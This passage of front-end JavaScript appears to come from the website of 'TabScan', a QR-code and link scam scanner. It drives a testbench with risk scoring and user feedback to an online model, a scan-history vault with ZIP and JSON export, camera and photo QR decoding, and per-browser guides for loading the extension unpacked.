  function updateLoopStatusChip() {
    const chip = $("tb-loop-chip");
    if (!chip) return;
    chip.textContent = `ML Loop: ${state.onlineModel.totalObserved || 0} observed \u2022 ${state.patterns.length} learned patterns`;
  }

  function recordAndAnalyze(input) {
    if (!Engine) return null;
    const base = Engine.analyzeScan(
      { ...input, allowlistDomains: state.allowlistDomains },
      state.onlineModel,
    );
    const looped = Engine.applyLoopingFeedback(
      base,
      state.patterns,
      state.allowlistDomains,
      state.onlineModel,
    );
    state.patterns = looped.updatedPatterns;
    state.onlineModel = looped.updatedModel;

    const stamped = { ...looped.analysis, lastSeenAt: Date.now() };
    const dupIdx = state.history.findIndex(
      (item) => item.rawContent === stamped.rawContent && item.source === stamped.source,
    );
    if (dupIdx >= 0) state.history.splice(dupIdx, 1);
    state.history.unshift(stamped);
    if (state.history.length > 40) state.history.length = 40;

    saveDemoState();
    updateLoopStatusChip();
    renderVaultReplica();
    return stamped;
  }

  function switchTestbenchTab(tabKey) {
    document.querySelectorAll("[data-tb-tab]").forEach((btn) => {
      const active = btn.dataset.tbTab === tabKey;
      btn.classList.toggle("is-active", active);
      btn.setAttribute("aria-selected", String(active));
    });
    document.querySelectorAll("[data-tb-pane]").forEach((pane) => {
      pane.hidden = pane.dataset.tbPane !== tabKey;
    });
  }

  function setSandboxMode(mode) {
    state.sandboxMode = mode;
    $("tb-mode-qr")?.classList.toggle("is-active", mode === "qr");
    $("tb-mode-link")?.classList.toggle("is-active", mode === "link");
  }

  function renderAnalysisOutput(analysis) {
    if (!analysis || !Engine) return;
    state.currentAnalysis = analysis;

    const qrCard = $("tb-qr-preview-card");
    const qrCanvas = $("tb-qr-canvas");
    if (qrCard && qrCanvas) {
      qrCard.hidden = state.sandboxMode !== "qr";
      if (state.sandboxMode === "qr" && QrLibs?.qrToCanvas) {
        QrLibs.qrToCanvas(qrCanvas, analysis.rawContent || "https://www.google.com/", 124);
      }
    }

    const badge = $("tb-verdict-badge");
    badge.className = `verdict-pill ${analysis.verdict}`;
    badge.textContent = verdictLabel(analysis.verdict);

    $("tb-headline").textContent = analysis.headline;
    $("tb-score-num").textContent = `${analysis.score} / 100`;
    $("tb-target-url").textContent = analysis.resolvedUrl || analysis.displayTarget || analysis.rawContent;

    const ml = analysis.mlAssessment || {
      modelVersion: Engine.MODEL_VERSION,
      scamProbability: Math.max(4, 100 - analysis.score),
      confidence: "High",
    };
    const prob = Math.min(100, Math.max(0, Math.round(ml.scamProbability)));
    const confText = typeof ml.confidence === "number" ? `${ml.confidence}% confidence` : (ml.confidence || "High confidence");
    $("tb-model-ver").textContent = ml.modelVersion || Engine.MODEL_VERSION;
    $("tb-ml-prob").textContent = `${prob}%`;
    $("tb-ml-conf").textContent = confText;

    const fill = $("tb-risk-fill");
    fill.style.width = `${prob}%`;
    fill.className = `risk-fill ${analysis.verdict}`;

    const fields = Object.entries(analysis.payload?.fields || {});
    $("tb-decoded-list").innerHTML = fields.length
      ? fields
          .map(
            ([k, v]) =>
              `<div class="decoded-row"><span>${escapeHtml(k)}</span><code>${escapeHtml(v)}</code></div>`,
          )
          .join("")
      : `<div class="decoded-row"><span>Payload Type</span><code>${escapeHtml(analysis.payload?.label || "URL")}</code></div>`;

    const reasonsEl = $("tb-reasons-list");
    reasonsEl.innerHTML = analysis.reasons?.length
      ? analysis.reasons
          .map(
            (r) =>
              `<li class="reason-item sev-${escapeHtml(r.severity || "medium")}"><strong>${escapeHtml(r.title)}</strong><span>${escapeHtml(r.detail)}</span></li>`,
          )
          .join("")
      : `<li class="reason-item sev-safe"><strong>Clean signal profile</strong><span>Passed all TabScan-ML-v3.0 lexical, hosting, and transport checks.</span></li>`;

    $("tb-ai-summary").textContent = Engine.localSimpleSummary(analysis);

    const openBtn = $("tb-open-btn");
    if (openBtn) openBtn.disabled = !getOpenableTarget(analysis);
  }

  function runTestbenchAnalysis() {
    const payloadInput = $("tb-payload-input");
    if (!payloadInput || !Engine) return;
    const raw = (payloadInput.value || "").trim();
    if (!raw) return;
    const anchorText = ($("tb-anchor-input")?.value || "").trim();
    const analysis = recordAndAnalyze({
      source: state.sandboxMode,
      rawContent: raw,
      anchorText,
    });
    renderAnalysisOutput(analysis);
  }

  function renderVaultReplica() {
    const listEl = $("vault-history-list");
    if (!listEl) return;

    const all = state.history;
    const safeList = all.filter((x) => x.verdict === "safe");
    const cautionList = all.filter((x) => x.verdict === "caution");
    const dangerList = all.filter((x) => x.verdict === "dangerous");

    $("vault-count-all").textContent = String(all.length);
    $("vault-count-safe").textContent = String(safeList.length);
    $("vault-count-caution").textContent = String(cautionList.length);
    $("vault-count-dangerous").textContent = String(dangerList.length);

    document.querySelectorAll("[data-verdict-filter]").forEach((btn) => {
      btn.classList.toggle("is-active", btn.dataset.verdictFilter === state.vaultFilter);
    });

    const q = state.vaultSearch.trim().toLowerCase();
    const filtered = all.filter((item) => {
      if (state.vaultFilter !== "all" && item.verdict !== state.vaultFilter) return false;
      if (q) {
        const hay = `${item.rawContent} ${item.displayTarget} ${item.headline}`.toLowerCase();
        if (!hay.includes(q)) return false;
      }
      return true;
    });

    if (!filtered.length) {
      listEl.innerHTML = `<div style="padding:20px;text-align:center;color:var(--muted);font-size:0.86rem;">No scanned records match this filter.</div>`;
      return;
    }

    listEl.innerHTML = filtered
      .slice(0, 16)
      .map((item, idx) => {
        const openable = Boolean(getOpenableTarget(item));
        const kind = item.source === "qr" ? "QR" : "LINK";
        return `
          <div class="history-row">
            <div class="history-row-meta">
              <div style="display:flex;align-items:center;gap:8px;flex-wrap:wrap;">
                <span class="verdict-pill ${escapeHtml(item.verdict)}">${escapeHtml(verdictLabel(item.verdict))} &bull; ${item.score}</span>
                <span class="mono" style="font-size:0.68rem;color:var(--muted);">${kind}</span>
                <strong style="font-size:0.86rem;">${escapeHtml(item.headline)}</strong>
              </div>
              <div class="history-row-url">${escapeHtml(item.displayTarget || item.rawContent)}</div>
            </div>
            <button type="button" class="tb-btn lime" data-vault-open-idx="${idx}" ${openable ? "" : "disabled"}>Open</button>
          </div>
        `;
      })
      .join("");

    listEl.querySelectorAll("[data-vault-open-idx]").forEach((btn) => {
      btn.addEventListener("click", () => {
        const item = filtered[Number(btn.dataset.vaultOpenIdx)];
        if (item) openTargetSafely(item);
      });
    });
  }

  function initTestbench() {
    if (!Engine || !$("tb-payload-input")) return;

    seedTestbenchState(false);
    updateLoopStatusChip();
    renderVaultReplica();

    const modelSel = $("tb-nvidia-model");
    if (modelSel && Array.isArray(Engine.NVIDIA_MODELS)) {
      modelSel.innerHTML = Engine.NVIDIA_MODELS.map(
        (m) => `<option value="${escapeHtml(m.id)}">${escapeHtml(m.label)}</option>`,
      ).join("");
    }

    document.querySelectorAll("[data-tb-tab]").forEach((btn) => {
      btn.addEventListener("click", () => switchTestbenchTab(btn.dataset.tbTab));
    });

    $("tb-mode-qr")?.addEventListener("click", () => {
      setSandboxMode("qr");
      runTestbenchAnalysis();
    });
    $("tb-mode-link")?.addEventListener("click", () => {
      setSandboxMode("link");
      runTestbenchAnalysis();
    });

    document.querySelectorAll("[data-preset]").forEach((btn) => {
      btn.addEventListener("click", () => {
        const preset = PRESETS[btn.dataset.preset];
        if (!preset) return;
        setSandboxMode(preset.mode);
        $("tb-payload-input").value = preset.payload;
        $("tb-anchor-input").value = preset.anchor || "";
        runTestbenchAnalysis();
      });
    });

    $("tb-analyze-btn")?.addEventListener("click", runTestbenchAnalysis);
    $("tb-reset-btn")?.addEventListener("click", () => {
      const def = PRESETS["chatgpt-qr"];
      setSandboxMode(def.mode);
      $("tb-payload-input").value = def.payload;
      $("tb-anchor-input").value = "";
      runTestbenchAnalysis();
    });

    $("tb-open-btn")?.addEventListener("click", () => {
      if (state.currentAnalysis) openTargetSafely(state.currentAnalysis);
    });

    $("tb-scam-btn")?.addEventListener("click", () => {
      if (!state.currentAnalysis) return;
      const res = Engine.applyUserFeedback(
        state.currentAnalysis,
        "confirmed_scam",
        state.patterns,
        state.onlineModel,
      );
      state.patterns = res.updatedPatterns;
      state.onlineModel = res.updatedModel;
      const idx = state.history.findIndex((h) => h.rawContent === res.updatedAnalysis.rawContent);
      if (idx >= 0) state.history[idx] = res.updatedAnalysis;
      saveDemoState();
      updateLoopStatusChip();
      renderAnalysisOutput(res.updatedAnalysis);
      renderVaultReplica();
      $("tb-loop-feedback-msg").textContent = "Confirmed scam! Online SGD weights & repeating scam patterns updated.";
    });

    $("tb-safe-btn")?.addEventListener("click", () => {
      if (!state.currentAnalysis) return;
      const res = Engine.applyUserFeedback(
        state.currentAnalysis,
        "false_positive",
        state.patterns,
        state.onlineModel,
      );
      state.patterns = res.updatedPatterns;
      state.onlineModel = res.updatedModel;
      let host = "";
      try {
        host = new URL(res.updatedAnalysis.resolvedUrl || res.updatedAnalysis.payload?.url || "").hostname;
      } catch {
        host = "";
      }
      if (host && !state.allowlistDomains.includes(host)) {
        state.allowlistDomains.push(host);
      }
      const idx = state.history.findIndex((h) => h.rawContent === res.updatedAnalysis.rawContent);
      if (idx >= 0) state.history[idx] = res.updatedAnalysis;
      saveDemoState();
      updateLoopStatusChip();
      renderAnalysisOutput(res.updatedAnalysis);
      renderVaultReplica();
      $("tb-loop-feedback-msg").textContent = host
        ? `Marked safe and added "${host}" to your demo allowlist.`
        : "Marked safe and updated adaptive ML weights.";
    });

    $("tb-explain-btn")?.addEventListener("click", async () => {
      if (!state.currentAnalysis) return;
      const btn = $("tb-explain-btn");
      btn.disabled = true;
      btn.textContent = "Explaining...";
      try {
        const apiKey = $("tb-nvidia-key")?.value || "";
        const model = $("tb-nvidia-model")?.value || Engine.NVIDIA_MODELS[0]?.id;
        const result = await Engine.summarizeScan(state.currentAnalysis, { apiKey, model });
        $("tb-ai-summary").textContent = result.error
          ? `${result.summary} (Fallback note: ${result.error})`
          : result.summary;
      } finally {
        btn.disabled = false;
        btn.textContent = "Explain with AI / Local";
      }
    });

    // Vault tab controls
    document.querySelectorAll("[data-verdict-filter]").forEach((btn) => {
      btn.addEventListener("click", () => {
        state.vaultFilter = btn.dataset.verdictFilter || "all";
        renderVaultReplica();
      });
    });

    $("vault-search-input")?.addEventListener("input", (e) => {
      state.vaultSearch = e.target.value || "";
      renderVaultReplica();
    });

    $("vault-export-zip-btn")?.addEventListener("click", () => {
      const zipBytes = Engine.buildVaultZip({
        history: state.history,
        patterns: state.patterns,
        storageStatus: { engine: "IndexedDB Local Vault (Demo)", usedEntries: state.history.length },
        mlModel: state.onlineModel,
      });
      downloadBlob(new Blob([zipBytes], { type: "application/zip" }), "tabscan-vault-export.zip");
    });

    $("vault-export-json-btn")?.addEventListener("click", () => {
      const json = JSON.stringify(
        {
          exportedAt: new Date().toISOString(),
          modelVersion: Engine.MODEL_VERSION,
          onlineModel: state.onlineModel,
          patterns: state.patterns,
          history: state.history,
        },
        null,
        2,
      );
      downloadBlob(new Blob([json], { type: "application/json" }), "tabscan-vault-export.json");
    });

    $("vault-clear-btn")?.addEventListener("click", () => {
      seedTestbenchState(true);
      updateLoopStatusChip();
      renderVaultReplica();
      runTestbenchAnalysis();
    });

    // Camera & Photo QR Scanner
    initCameraTab();

    // Run initial analysis
    runTestbenchAnalysis();
  }

  function initCameraTab() {
    const video = $("cam-video");
    const canvas = $("cam-canvas");
    if (!video || !canvas || !QrLibs) return;
    const ctx = canvas.getContext("2d", { willReadFrequently: true });

    async function decodeDual(w, h) {
      if ("BarcodeDetector" in window) {
        try {
          if (!state.camDetector) {
            state.camDetector = new window.BarcodeDetector({ formats: ["qr_code"] });
          }
          const codes = await state.camDetector.detect(canvas);
          if (codes?.length && codes[0].rawValue) return codes[0].rawValue;
        } catch {
          // Fallback to jsQR below.
        }
      }
      const imgData = ctx.getImageData(0, 0, w, h);
      return QrLibs.decodeQrRgba(imgData.data, w, h, { inversionAttempts: "attemptBoth" });
    }

    function renderCamRecent() {
      const wrap = $("cam-recent-list");
      if (!wrap) return;
      if (!state.camRecent.length) {
        wrap.innerHTML = `<div style="font-size:0.8rem;color:var(--muted);">Decoded QR results appear here with one-click Open.</div>`;
        return;
      }
      wrap.innerHTML = state.camRecent
        .map((item, idx) => {
          const openable = Boolean(getOpenableTarget(item));
          return `
            <div class="history-row" style="padding:8px 10px;">
              <div class="history-row-meta">
                <span class="verdict-pill ${escapeHtml(item.verdict)}">${escapeHtml(verdictLabel(item.verdict))}</span>
                <div class="history-row-url">${escapeHtml(item.displayTarget || item.rawContent)}</div>
              </div>
              <button type="button" class="tb-btn lime" style="padding:5px 11px;font-size:0.72rem;" data-cam-open="${idx}" ${openable ? "" : "disabled"}>Open</button>
            </div>
          `;
        })
        .join("");
      wrap.querySelectorAll("[data-cam-open]").forEach((btn) => {
        btn.addEventListener("click", () => {
          const item = state.camRecent[Number(btn.dataset.camOpen)];
          if (item) openTargetSafely(item);
        });
      });
    }

    function handleDecoded(raw) {
      const now = Date.now();
      if (!raw || (raw === state.camLastRaw && now - state.camLastScanAt < 2500)) return;
      state.camLastRaw = raw;
      state.camLastScanAt = now;

      const analysis = recordAndAnalyze({ source: "qr", rawContent: raw });
      if (!analysis) return;
      state.currentCamAnalysis = analysis;
      state.camRecent = [analysis, ...state.camRecent.filter((x) => x.rawContent !== raw)].slice(0, 6);

      const badge = $("cam-verdict-badge");
      badge.className = `verdict-pill ${analysis.verdict}`;
      badge.textContent = verdictLabel(analysis.verdict);
      $("cam-score").textContent = `${analysis.score} / 100`;
      $("cam-headline").textContent = analysis.headline;
      $("cam-target").textContent = analysis.resolvedUrl || analysis.displayTarget || analysis.rawContent;
      $("cam-open-btn").disabled = !getOpenableTarget(analysis);
      $("cam-status-pill").textContent = `Scanned: ${verdictLabel(analysis.verdict)}`;

      $("cam-reasons").innerHTML = (analysis.reasons || []).length
        ? analysis.reasons
            .slice(0, 4)
            .map(
              (r) =>
                `<li class="reason-item sev-${escapeHtml(r.severity || "medium")}"><strong>${escapeHtml(r.title)}</strong><span>${escapeHtml(r.detail)}</span></li>`,
            )
            .join("")
        : `<li class="reason-item sev-safe"><strong>Clean QR payload</strong><span>Passed TabScan-ML-v3.0 checks.</span></li>`;

      renderCamRecent();
    }

    function stopCam() {
      if (state.camTimer) {
        window.clearInterval(state.camTimer);
        state.camTimer = null;
      }
      if (state.camStream) {
        state.camStream.getTracks().forEach((t) => t.stop());
        state.camStream = null;
      }
      video.srcObject = null;
      $("cam-placeholder").hidden = false;
      $("cam-start-btn").disabled = false;
      $("cam-stop-btn").disabled = true;
      $("cam-status-pill").textContent = "Stopped";
    }

    $("cam-start-btn")?.addEventListener("click", async () => {
      if (!navigator.mediaDevices?.getUserMedia) {
        $("cam-status-pill").textContent = "Camera unavailable — use Upload QR Photo";
        return;
      }
      try {
        const stream = await navigator.mediaDevices.getUserMedia({
          video: { facingMode: "environment", width: { ideal: 960 } },
          audio: false,
        });
        state.camStream = stream;
        video.srcObject = stream;
        await video.play();
        $("cam-placeholder").hidden = true;
        $("cam-start-btn").disabled = true;
        $("cam-stop-btn").disabled = false;
        $("cam-status-pill").textContent = "Scanning live video...";

        state.camTimer = window.setInterval(async () => {
          if (!video.videoWidth || !video.videoHeight) return;
          const scale = Math.min(1, 720 / Math.max(video.videoWidth, video.videoHeight));
          const w = Math.max(64, Math.round(video.videoWidth * scale));
          const h = Math.max(64, Math.round(video.videoHeight * scale));
          canvas.width = w;
          canvas.height = h;
          ctx.drawImage(video, 0, 0, w, h);
          const decoded = await decodeDual(w, h);
          if (decoded) handleDecoded(decoded);
        }, 320);
      } catch {
        $("cam-status-pill").textContent = "Camera blocked — try Upload QR Photo";
      }
    });

    $("cam-stop-btn")?.addEventListener("click", stopCam);

    $("cam-upload-input")?.addEventListener("change", (e) => {
      const file = e.target.files?.[0];
      if (!file) return;
      const reader = new FileReader();
      reader.onload = () => {
        const img = new Image();
        img.onload = async () => {
          const pad = 20;
          const scale = Math.min(1, 1100 / Math.max(img.width, img.height));
          const dw = Math.max(64, Math.round(img.width * scale));
          const dh = Math.max(64, Math.round(img.height * scale));
          canvas.width = dw + pad * 2;
          canvas.height = dh + pad * 2;
          ctx.fillStyle = "#ffffff";
          ctx.fillRect(0, 0, canvas.width, canvas.height);
          ctx.drawImage(img, pad, pad, dw, dh);
          let decoded = await decodeDual(canvas.width, canvas.height);
          if (!decoded) {
            canvas.width = dw;
            canvas.height = dh;
            ctx.drawImage(img, 0, 0, dw, dh);
            decoded = await decodeDual(dw, dh);
          }
          if (decoded) {
            handleDecoded(decoded);
          } else {
            $("cam-status-pill").textContent = "No readable QR found in image";
          }
        };
        img.src = String(reader.result || "");
      };
      reader.readAsDataURL(file);
      e.target.value = "";
    });

    $("cam-open-btn")?.addEventListener("click", () => {
      if (state.currentCamAnalysis) openTargetSafely(state.currentCamAnalysis);
    });

    renderCamRecent();
  }

  /* ==========================================================================
     6. DEDICATED MULTI-BROWSER DOWNLOADS PAGE LOGIC
     ========================================================================== */
  const BROWSER_GUIDES = {
    chrome: {
      name: "Google Chrome",
      url: "chrome://extensions",
      devNote: "Enable the Developer mode switch in the top-right corner of the extensions page.",
    },
    brave: {
      name: "Brave Browser",
      url: "brave://extensions",
      devNote: "Toggle Developer mode ON in the top-right corner of Brave's extensions page.",
    },
    edge: {
      name: "Microsoft Edge",
      url: "edge://extensions",
      devNote: "Turn on Developer mode in the left-hand sidebar (or top-right depending on Edge version).",
    },
    arc: {
      name: "Arc Browser",
      url: "arc://extensions",
      devNote: "Enable Developer mode in the top-right corner, then load the extracted TabScan folder.",
    },
    opera: {
      name: "Opera & Opera GX",
      url: "opera://extensions",
      devNote: "Enable Developer mode at the top-right of Opera's extensions manager, then click Load unpacked.",
    },
    vivaldi: {
      name: "Vivaldi",
      url: "vivaldi://extensions",
      devNote: "Enable Developer mode in the top-right of Vivaldi's extensions view and select the extracted folder.",
    },
  };

  function initDownloadsPage() {
    const guideBox = $("install-guide-box");
    if (!guideBox) return;

    function selectBrowser(key) {
      const info = BROWSER_GUIDES[key] || BROWSER_GUIDES.chrome;
      document.querySelectorAll("[data-browser-card]").forEach((card) => {
        card.classList.toggle("is-selected", card.dataset.browserCard === key);
      });
      $("guide-browser-tag").textContent = `GUIDED INSTALL \u2022 ${info.name.toUpperCase()}`;
      $("guide-browser-title").textContent = `Installing TabScan in ${info.name}`;
      $("guide-ext-url").textContent = info.url;
      $("guide-dev-note").textContent = info.devNote;
      const copyBtn = $("guide-copy-btn");
      if (copyBtn) {
        copyBtn.dataset.copyUrl = info.url;
        copyBtn.querySelector("span").textContent = `Copy ${info.url}`;
      }
    }

    document.querySelectorAll("[data-browser-select]").forEach((btn) => {
      btn.addEventListener("click", () => {
        selectBrowser(btn.dataset.browserSelect);
        guideBox.scrollIntoView({ behavior: "smooth", block: "nearest" });
      });
    });

    document.querySelectorAll("[data-copy-url], #guide-copy-btn").forEach((btn) => {
      btn.addEventListener("click", async () => {
        const url = btn.dataset.copyUrl || $("guide-ext-url")?.textContent || "chrome://extensions";
        const labelSpan = btn.querySelector("span");
        const prev = labelSpan ? labelSpan.textContent : btn.textContent;
        try {
          await navigator.clipboard.writeText(url);
          if (labelSpan) labelSpan.textContent = `Copied ${url}!`;
          else btn.textContent = "Copied!";
        } catch {
          if (labelSpan) labelSpan.textContent = url;
          else btn.textContent = url;
        }
        window.setTimeout(() => {
          if (labelSpan) labelSpan.textContent = prev;
          else btn.textContent = prev;
        }, 1600);
      });
    });

    selectBrowser("chrome");
  }

  document.addEventListener("DOMContentLoaded", () => {
    initGlobalChrome();
    initHeroCircularWheel();
    initStickyFeatures();
    initTechDial();
    initTestbench();
    initDownloadsPage();
  });
})();
